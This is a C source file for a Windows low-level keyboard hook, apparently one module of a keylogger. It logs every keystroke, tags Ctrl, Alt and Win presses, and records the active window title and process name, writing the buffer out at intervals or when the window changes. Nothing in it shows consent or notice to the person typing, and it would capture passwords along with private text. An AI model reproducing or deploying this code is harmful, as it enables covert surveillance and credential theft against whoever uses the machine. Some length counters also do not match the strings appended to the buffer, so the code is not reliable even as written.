#include <windows.h>
#include <time.h>
#include <string.h>
#include "../includes/config.h"
#include "../includes/keyboard.h"
#include "../includes/logger.h"
#include "../includes/utils.h"

LRESULT CALLBACK Keyboard_HookProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) {
        KBDLLHOOKSTRUCT* pKeyboard = (KBDLLHOOKSTRUCT*)lParam;
        DWORD vkCode = pKeyboard->vkCode;
        
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN) {
            
            if (vkCode == VK_LWIN || vkCode == VK_RWIN) {
                if (!g_winPressed) {
                    g_winPressed = TRUE;
                    if (g_bufferIndex + 9 < BUFFER_SIZE - 1) {
                        strcat(g_keyBuffer, "[WIN-DN]");
                        g_bufferIndex += 9;
                    }
                }
                return CallNextHookEx(g_hKeyHook, nCode, wParam, lParam);
            }
            
            if (vkCode == VK_LSHIFT || vkCode == VK_RSHIFT || vkCode == VK_SHIFT) {
                return CallNextHookEx(g_hKeyHook, nCode, wParam, lParam);
            }
            
            if (vkCode == VK_LCONTROL || vkCode == VK_RCONTROL || vkCode == VK_CONTROL) {
                if (!g_ctrlPressed) {
                    g_ctrlPressed = TRUE;
                    if (g_bufferIndex + 9 < BUFFER_SIZE - 1) {
                        strcat(g_keyBuffer, "[CTRL-DN]");
                        g_bufferIndex += 9;
                    }
                }
                return CallNextHookEx(g_hKeyHook, nCode, wParam, lParam);
            }
            
            if (vkCode == VK_LMENU || vkCode == VK_RMENU || vkCode == VK_MENU) {
                if (!g_altPressed) {
                    g_altPressed = TRUE;
                    if (g_bufferIndex + 8 < BUFFER_SIZE - 1) {
                        strcat(g_keyBuffer, "[ALT-DN]");
                        g_bufferIndex += 8;
                    }
                }
                return CallNextHookEx(g_hKeyHook, nCode, wParam, lParam);
            }
            
            if (vkCode == VK_CAPITAL || vkCode == VK_NUMLOCK || vkCode == VK_SCROLL) {
                return CallNextHookEx(g_hKeyHook, nCode, wParam, lParam);
            }
            
            HWND currentActiveWindow = GetForegroundWindow();
            if (currentActiveWindow != g_lastActiveWindow && currentActiveWindow != g_hWnd) {
                if (g_bufferIndex > 0) {
                    Logger_WriteBuffer();
                }
                
                g_lastActiveWindow = currentActiveWindow;
                Logger_GetActiveWindowInfo(g_currentWindowTitle, g_currentProcessName, 
                                          MAX_WINDOW_TITLE, MAX_PROCESS_NAME);
                
                time_t now = time(NULL);
                g_intervalStartTime = now;
                struct tm* t = localtime(&now);
                g_intervalStartStruct = *t;
            }
            
            time_t now = time(NULL);
            
            if (g_intervalStartTime == 0) {
                g_intervalStartTime = now;
                struct tm* t = localtime(&now);
                g_intervalStartStruct = *t;
                
                Logger_GetActiveWindowInfo(g_currentWindowTitle, g_currentProcessName, 
                                          MAX_WINDOW_TITLE, MAX_PROCESS_NAME);
                g_lastActiveWindow = GetForegroundWindow();
            }
            
            if (now - g_intervalStartTime >= INTERVAL_SECONDS) {
                Logger_WriteBuffer();
                g_intervalStartTime = now;
                struct tm* t = localtime(&now);
                g_intervalStartStruct = *t;
                
                Logger_GetActiveWindowInfo(g_currentWindowTitle, g_currentProcessName, 
                                          MAX_WINDOW_TITLE, MAX_PROCESS_NAME);
                g_lastActiveWindow = GetForegroundWindow();
            }
            
            char* key = Keyboard_VKCodeToChar(vkCode);
            int keyLen = strlen(key);
            
            if (keyLen > 0 && g_bufferIndex + keyLen < BUFFER_SIZE - 1) {
                strcat(g_keyBuffer, key);
                g_bufferIndex += keyLen;
            }
            
            g_lastKeypressTime = now;
        }
        else if (wParam == WM_KEYUP || wParam == WM_SYSKEYUP) {
            if (vkCode == VK_LWIN || vkCode == VK_RWIN) {
                if (g_winPressed) {
                    g_winPressed = FALSE;
                    if (g_bufferIndex + 8 < BUFFER_SIZE - 1) {
                        strcat(g_keyBuffer, "[WIN-UP]");
                        g_bufferIndex += 8;
                    }
                }
                return CallNextHookEx(g_hKeyHook, nCode, wParam, lParam);
            }
            
            if (vkCode == VK_LSHIFT || vkCode == VK_RSHIFT || vkCode == VK_SHIFT) {
                return CallNextHookEx(g_hKeyHook, nCode, wParam, lParam);
            }
            
            if (vkCode == VK_LCONTROL || vkCode == VK_RCONTROL || vkCode == VK_CONTROL) {
                if (g_ctrlPressed) {
                    g_ctrlPressed = FALSE;
                    if (g_bufferIndex + 9 < BUFFER_SIZE - 1) {
                        strcat(g_keyBuffer, "[CTRL-UP]");
                        g_bufferIndex += 9;
                    }
                }
            }
            
            if (vkCode == VK_LMENU || vkCode == VK_RMENU || vkCode == VK_MENU) {
                if (g_altPressed) {
                    g_altPressed = FALSE;
                    if (g_bufferIndex + 8 < BUFFER_SIZE - 1) {
                        strcat(g_keyBuffer, "[ALT-UP]");
                        g_bufferIndex += 8;
                    }
                }
            }
        }
    }
    return CallNextHookEx(g_hKeyHook, nCode, wParam, lParam);
}